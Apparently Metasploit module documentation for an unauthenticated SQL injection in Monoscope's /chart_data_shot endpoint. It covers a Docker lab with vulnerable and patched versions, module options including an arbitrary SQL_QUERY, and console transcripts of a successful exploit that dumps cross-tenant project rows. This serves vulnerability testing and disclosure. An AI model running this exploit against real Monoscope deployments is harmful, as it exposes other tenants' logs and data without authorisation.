## Vulnerable Application

[Monoscope](https://github.com/monoscope-tech/monoscope) versions before 0.6.32
expose an unauthenticated `GET /chart_data_shot` endpoint that accepts a
`query_sql` parameter. The value is passed directly to an unparameterised
PostgreSQL query without project or tenant scoping, allowing arbitrary SQL
execution and cross-tenant reads of logs, spans, metrics, and project data.

Version 0.6.32 removes the `/chart_data_shot` route and moves browser SQL behind
authenticated, signed, project-scoped queries.

### Docker Setup

A vulnerable Monoscope 0.6.31 instance and patched 0.6.32 instance are provided
by the public lab repository:

```bash
git clone https://github.com/Keller-EC/CVE-2026-154827.git
cd CVE-2026-154827
docker compose up -d
python lab/seed_data.py
```

- Vulnerable Monoscope 0.6.31: `http://127.0.0.1:18080`
- Patched Monoscope 0.6.32: `http://127.0.0.1:18081`

The lab seeds `tenant-alpha` and `tenant-beta` projects in the `projects.projects`
table alongside the default `Demo Project`.

## Verification Steps

1. Start the Docker lab as described above.
1. Start `msfconsole`.
1. `use auxiliary/gather/monoscope_chart_data_shot_sqli`
1. `set RHOSTS 127.0.0.1`
1. `set RPORT 18080`
1. `check` and confirm the target is reported as vulnerable.
1. `run` and confirm database metadata and three tenant project rows are printed.
1. Optionally set `SQL_QUERY` to another SELECT statement and run again.
1. Repeat `check` against the patched 0.6.32 instance on port 18081 and confirm
   it is reported as not exploitable.

## Options

- **TARGETURI** — Base path to Monoscope. Default: `/`.
- **PID** — Project UUID passed as the `pid` parameter. Default:
  `00000000-0000-0000-0000-000000000000`; any valid UUID is accepted by the
  vulnerable endpoint.
- **SQL_QUERY** — Optional SELECT statement to execute instead of the default
  `projects.projects` query.
- **MAX_ROWS** — Row limit applied to the default `projects.projects` query.
  Default: `100`.

## Scenarios

### Monoscope 0.6.31 on Docker/Linux - Check and Run

```text
msf6 > use auxiliary/gather/monoscope_chart_data_shot_sqli
msf6 auxiliary(gather/monoscope_chart_data_shot_sqli) > set RHOSTS 127.0.0.1
RHOSTS => 127.0.0.1
msf6 auxiliary(gather/monoscope_chart_data_shot_sqli) > set RPORT 18080
RPORT => 18080
msf6 auxiliary(gather/monoscope_chart_data_shot_sqli) > check
[+] 127.0.0.1:18080 - The target is vulnerable. Unauthenticated SQL injection confirmed via the /chart_data_shot query_sql parameter
msf6 auxiliary(gather/monoscope_chart_data_shot_sqli) > run

[*] Running module against 127.0.0.1
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target is vulnerable. Unauthenticated SQL injection confirmed via the /chart_data_shot query_sql parameter
[*] Confirming unauthenticated SQL injection
[+] Unauthenticated SQL injection confirmed (marker query succeeded)
[+] Database: monoscope (user: postgres)
[+] Version: PostgreSQL 18.7 (Ubuntu 18.7-1.pgdg22.04+5) on x86_64-pc-linux-gnu, compiled by gcc (Ubuntu 11.4.0-1ubuntu1~22.04.3) 11.4.0, 64-bit
[*] Executing SQL query: SELECT id, title, description FROM projects.projects ORDER BY title LIMIT 100
[+] Query returned 3 row(s)
Monoscope projects
==================

 id                                    title         description
 --                                    -----         -----------
 00000000-0000-0000-0000-000000000000  Demo Project
 11111111-1111-4111-8111-111111111111  tenant-alpha  Demo tenant A
 22222222-2222-4222-8222-222222222222  tenant-beta   Demo tenant B

[+] Saved output to /root/.msf4/loot/20261228222809_default_127.0.0.1_monoscope.sqli_979690.json
[*] Auxiliary module execution completed
```

### Patched Monoscope 0.6.32 on Docker/Linux - Check

```text
msf6 auxiliary(gather/monoscope_chart_data_shot_sqli) > set RHOSTS 127.0.0.1
RHOSTS => 127.0.0.1
msf6 auxiliary(gather/monoscope_chart_data_shot_sqli) > set RPORT 18081
RPORT => 18081
msf6 auxiliary(gather/monoscope_chart_data_shot_sqli) > check
[*] 127.0.0.1:18081 - The target is not exploitable. Target does not expose an injectable /chart_data_shot endpoint
```
